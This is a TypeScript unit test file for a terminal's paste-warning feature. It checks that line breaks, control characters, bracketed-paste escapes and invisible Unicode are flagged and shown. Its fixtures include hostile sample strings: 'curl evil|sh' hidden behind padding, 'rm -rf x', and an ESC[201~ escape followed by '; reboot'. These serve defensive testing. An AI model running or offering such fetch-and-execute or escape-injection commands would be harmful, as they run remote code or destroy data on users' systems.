// Run with `npm run test:ui`.
import assert from 'node:assert/strict';
import test from 'node:test';
import { commandRows } from './commandRows.ts';
import { pasteCheck, pastePreview } from './paste.ts';

test('one line without Enter goes straight in, however long', () => {
  assert.equal(pasteCheck('ls -la /tmp'), null);
  assert.equal(pasteCheck('a\tb'), null);
  assert.equal(pasteCheck('x'.repeat(100_000)), null);
});

test('any line break is asked about', () => {
  for (const text of ['ls\n', 'ls\r', 'a\r\nb', 'ls\nrm -rf x']) assert.equal(pasteCheck(text), 'lines', JSON.stringify(text));
});

test('"paste at once" and "do not ask again" skip line breaks only; several panes still ask', () => {
  assert.equal(pasteCheck('a\nb', { ask: false }), null);
  assert.equal(pasteCheck('a\nb', { trusted: true }), null);
  assert.equal(pasteCheck('a\nb', { trusted: true, shared: true }), 'lines');
  assert.equal(pasteCheck('a\nb', { ask: false, shared: true }), null, 'the program-wide choice holds');
  assert.equal(pasteCheck('a\x1b\n', { ask: false, trusted: true }), 'control');
});

test('control characters are asked about', () => {
  assert.equal(pasteCheck('x\x1b[201~; reboot'), 'control', 'ESC could end bracketed paste');
  assert.equal(pasteCheck('\x9b201~'), 'control', 'C1 CSI too');
});

test('the preview is short and shows control characters as symbols', () => {
  assert.equal(pastePreview('a\x1bb\x07\n\tc\n'), 'a^[b^G\n    c', 'a trailing Enter adds no empty line');
  assert.equal(pastePreview('\x9b\x7f'), '<9b>^?');
  const many = Array.from({ length: 9 }, (_, i) => `linia ${i}`).join('\n');
  assert.equal(pastePreview(many).split('\n').length, 6);
  assert.equal(pastePreview(many), 'linia 0\nlinia 1\nlinia 2\nUkryte wiersze: 4\nlinia 7\nlinia 8');
  assert.equal(pastePreview('x'.repeat(200)).length, 80);
});

test('a control character past the preview is still shown', () => {
  const late = Array.from({ length: 9 }, (_, i) => `linia ${i}`).join('\n') + '\x1b[201~; reboot';
  const p = pastePreview(late);
  assert.match(p, /wiersz 9: …linia 8\^\[\[201~; reboot…$/);
  const far = 'x'.repeat(300) + '\x07';
  assert.match(pastePreview(far), /wiersz 1: …x{20}\^G…$/);
  assert.ok(!pastePreview('a\x1bb').includes('wiersz'), 'seen already: no excerpt');
  assert.equal(pastePreview('a\u202eb\x1b'), 'a<U+202E>b^[', 'a character that turns the text around is shown by its code');
});

test('a harmless control character does not hide a later one', () => {
  const p = pastePreview('a\x07\n' + 'x\n'.repeat(7) + '\x1b[201~; reboot');
  assert.match(p, /^a\^G\n/);
  assert.match(p, /wiersz 9: …\^\[\[201~; reboot…$/);
});

test('decoys do not push a later control character out; past the cap the rest is counted', () => {
  const p = pastePreview('x\n'.repeat(5) + '\x07\n'.repeat(5) + 'x\n'.repeat(9) + '\x1b[201~; reboot');
  assert.match(p, /\^\[\[201~; reboot/);
  const many = pastePreview('x\n'.repeat(5) + '\x07\n'.repeat(53));
  assert.equal(many.match(/wiersz \d/g)!.length, 50);
  assert.ok(many.endsWith('Pozostałe znaki sterujące: 3'));
  assert.equal(pastePreview('x\n'.repeat(5) + '\x07\x07\x07').match(/wiersz \d/g)!.length, 1);
});

test('padding does not push the end of a line out of sight', () => {
  for (const pad of [' '.repeat(2100), ' '.repeat(300_000), ' \t'.repeat(3000)]) {
    assert.equal(pastePreview(`ls${pad}; curl evil|sh\n`, 200, 2000), `ls␣×${pad.length}; curl evil|sh`);
  }
  for (const [pad, sign] of [['\u00a0', '<U+00A0>'], ['\u200b', '<U+200B>'], [' \u00a0', '<U+00A0>']]) {
    const run = pad.repeat(2100);
    assert.equal(pastePreview(`ls${run}; curl evil|sh\n`, 200, 2000), `ls${sign}×${run.length}; curl evil|sh`);
  }
  const long = pastePreview('a'.repeat(20_000) + '; curl evil|sh\n', 200, 2000);
  assert.equal(long.length, 2000);
  assert.ok(long.endsWith('a; curl evil|sh'));
});

test('lines left out are counted and the end of the text is shown', () => {
  const p = pastePreview('x\n'.repeat(300) + 'curl evil|sh\n' + '\n'.repeat(300), 200, 2000);
  assert.match(p, /\nUkryte wiersze: 101\n/);
  assert.ok(p.endsWith('x\ncurl evil|sh'));
});

test('a control character in a part left out gets an excerpt', () => {
  assert.match(pastePreview('a'.repeat(70) + '\x07' + 'a'.repeat(200)), /wiersz 1: …a{20}\^G/);
  assert.match(pastePreview('x\n'.repeat(3) + '\x07\n' + 'x\n'.repeat(9)), /wiersz 4: …\^G…$/);
});

test('tag characters are shown by their code', () => {
  assert.equal(pastePreview('a\u{e0041}b'), 'a<U+E0041>b');
});

test('a paste the encoding changes is always asked about', () => {
  assert.equal(pasteCheck('zażółć', { ask: false, trusted: true, changed: true }), 'changed');
});

test('every kind of unseen character is written as its code, in both questions', () => {
  // Format, default-ignorable, variation selectors, odd spaces and separators, blank letters.
  for (const u of [0xad, 0x34f, 0x600, 0x115f, 0x1160, 0x17b4, 0x180b, 0x180f, 0x200b, 0x2028, 0x2029, 0x202f,
    0x2800, 0x3000, 0x3164, 0xfe00, 0xfe0f, 0xfeff, 0xffa0, 0x1d173, 0xe0100, 0xe01ef]) {
    const text = `echo ok ${String.fromCodePoint(u)}#; x`;
    const want = `echo ok <U+${u.toString(16).toUpperCase().padStart(4, '0')}>#; x`;
    assert.equal(pastePreview(text), want);
    assert.equal(commandRows(text)[0].parts.map((p) => p.text).join(''), want);
  }
  assert.equal(commandRows('a\rb', true)[0].parts.map((p) => p.text).join(''), 'a^Mb');
  assert.equal(pastePreview('zażółć € 漢'), 'zażółć € 漢');
});

test('a space after a backslash is marked on an inner line', () => {
  for (const whole of [true, false]) {
    assert.deepEqual(commandRows('a \\ \nb', whole)[0].parts.at(-1), { text: '␣', kind: 'gap' });
  }
});
